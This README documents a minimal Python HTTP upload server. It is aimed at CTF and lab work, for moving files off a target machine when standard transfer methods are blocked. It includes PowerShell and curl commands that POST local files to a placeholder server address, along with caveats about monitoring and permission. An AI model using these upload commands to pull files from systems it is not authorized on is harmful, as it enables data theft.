## Upload Server

Simple Python 3 HTTP file upload server for quickly receiving files from Windows or other hosts.

### Features
- **No dependencies**: pure Python standard library
- **Simple uploads** over HTTP `POST`
- **Safe filenames** with conflict avoidance
- **Status page** at `GET /` with PowerShell examples

### Requirements
- Python 3.8+

### Installation
```bash
git clone https://github.com/0xarAPK/upload-server.git
cd upload-server
python3 -m venv .venv && source .venv/bin/activate  # optional
pip install -r requirements.txt
```

### Usage
```bash
python3 upload_server.py [port] [upload_directory]
# defaults: port 8080, upload_directory ./uploads
```

- Server binds to `0.0.0.0`.
- `GET /` returns a simple status page.
- `POST /upload` (or any path) uploads the request body as a file.
- Provide a custom filename via the `filename` header; otherwise a timestamped name is used.

### CTF Usage
- Intended for CTF, lab, and training scenarios where SCP/SMB/RDP/SSH or other standard file transfer methods are blocked, restricted, or monitored.
- Use only in environments you own or have explicit permission to test.
- Prefer running on an isolated interface/host accessible only to your target environment.
- This method is noisy: HTTP uploads and PowerShell `Invoke-WebRequest` are commonly logged and monitored.
- Can be trivially blocked by disabling/restricting PowerShell on the victim system.
- Easily flagged or blocked by network IDS/IPS and endpoint security; use only when stealth is not a requirement.

#### Examples
PowerShell (Windows):
```powershell
# Upload a single file
Invoke-WebRequest -Uri "http://<server-ip>:8080/upload" -Method POST -InFile "C:\path\to\file.txt"

# Upload with custom filename header
$headers = @{"filename" = "custom-name.txt"}
Invoke-WebRequest -Uri "http://<server-ip>:8080/upload" -Method POST -InFile "C:\path\to\file.txt" -Headers $headers
```

curl (Linux/macOS):
```bash
# Upload a file with a custom filename
curl -X POST --data-binary @/path/to/file \
  -H 'filename: custom-name.bin' \
  http://<server-ip>:8080/upload
```

### Security Notes
- This server has **no authentication** and is intended for **trusted/local networks only**.
- Do not expose directly to the internet. Restrict via firewall or run in an isolated environment.

### License
MIT — see `LICENSE`.
